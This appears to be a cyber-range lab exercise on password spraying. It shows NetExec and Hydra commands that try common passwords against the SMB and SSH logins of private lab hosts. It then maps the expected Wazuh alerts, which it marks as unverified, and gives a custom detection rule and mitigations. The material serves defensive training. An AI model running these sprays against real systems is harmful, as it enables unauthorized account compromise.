# 3. Password spraying

| | |
|---|---|
| ATT&CK | T1110.003 Brute Force: Password Spraying |
| From | kali 10.10.10.50 |
| Targets | dc01 10.10.10.10 (SMB), ubuntu 10.10.10.30 (SSH) |
| You need | The user names from the lab (`jdoe`, `asmith`, `svc_sql`) and `AD_USER_PASSWORD` from `.env` |

## Objective

Try one or two common passwords against every account instead of many passwords against one, the way real sprays stay under lockout limits. Then compare how Wazuh sees the same technique on Windows and on Linux.

## Steps

On `kali`:

```bash
mkdir -p ~/ex03 && cd ~/ex03
printf '%s\n' jdoe asmith svc_sql > users.txt

# 1. Read the lockout policy first (uses jdoe's real password)
nxc smb 10.10.10.10 -u jdoe -p 'PASTE_AD_USER_PASSWORD' --pass-pol
```

Note the lockout threshold. A new forest usually has none; if yours has one, keep each round to one password per account and wait out the observation window between rounds.

```bash
# 2. Two rounds of wrong guesses against the domain over SMB
nxc smb 10.10.10.10 -u users.txt -p 'Winter2026!' --continue-on-success
nxc smb 10.10.10.10 -u users.txt -p 'Welcome1' --continue-on-success

# 3. The round that works: every practice account shares one password
nxc smb 10.10.10.10 -u users.txt -p 'PASTE_AD_USER_PASSWORD' --continue-on-success

# 4. The same idea against SSH on the Ubuntu target
hydra -L users.txt -p 'Winter2026!' -t 4 ssh://10.10.10.30
```

Step 3 shows the real finding: three accounts, one password.

## What Wazuh should show (UNVERIFIED)

| Step | Host | Event | Rule id (UNVERIFIED) |
|---|---|---|---|
| 2 | dc01 | 4625 logon failure and 4776 credential validation, source 10.10.10.50, one per account per round | 60122 "Logon failure - Unknown user or bad password" for each 4625 |
| 2 | dc01 | Several failures in a short window | 60204 "Multiple Windows Logon Failures", only if the frequency threshold is reached; a slow spray is built not to reach it |
| 3 | dc01 | 4624 network logon (type 3) for each account from 10.10.10.50 | 60106 "Windows Logon Success" |
| 4 | ubuntu | `sshd` invalid user and failed password lines | 5710 "Attempt to login using a non-existent user"; 5760 "sshd: authentication failed"; 5712 or 5763 brute force rules if enough attempts land |

Threat Hunting filters: `data.win.eventdata.ipAddress: 10.10.10.50` for dc01, `data.srcip: 10.10.10.50` for ubuntu.

The likely result: Linux raises a brute force alert, Windows shows single failures that look like typos. Spraying is designed for exactly that. A rule that counts failures for different users from one source catches it:

```xml
<group name="local,windows,password_spray,">
  <!-- Three failed logons for different accounts from one address within two minutes. UNVERIFIED. -->
  <rule id="100110" level="10" frequency="3" timeframe="120">
    <if_matched_sid>60122</if_matched_sid>
    <same_field>win.eventdata.ipAddress</same_field>
    <different_field>win.eventdata.targetUserName</different_field>
    <description>Possible password spray from $(win.eventdata.ipAddress)</description>
    <mitre>
      <id>T1110.003</id>
    </mitre>
  </rule>
</group>
```

The build installs this rule with the Kerberoasting ones in `/var/ossec/etc/rules/cyberrange_rules.xml`. It is not yet confirmed on a real build: repeat step 2 and check whether it fires.

## Write it up

- Lockout threshold you found, and whether any account locked.
- Which steps alerted on Windows and on Linux, and at what level.
- Findings for the table: shared password across accounts (step 3), no lockout policy if that is what you found, spray not detected by the stock rules.
- Mitigations: unique passwords, a lockout threshold with a sensible window, and alerting on failures across many accounts from one source.

## Cleanup

```bash
rm -rf ~/ex03
```

NetExec also saves working credentials in its workspace database under `~/.nxc/workspaces/`; delete that folder too if you want them gone. Restore your snapshot so the next exercise starts without failed-logon history.
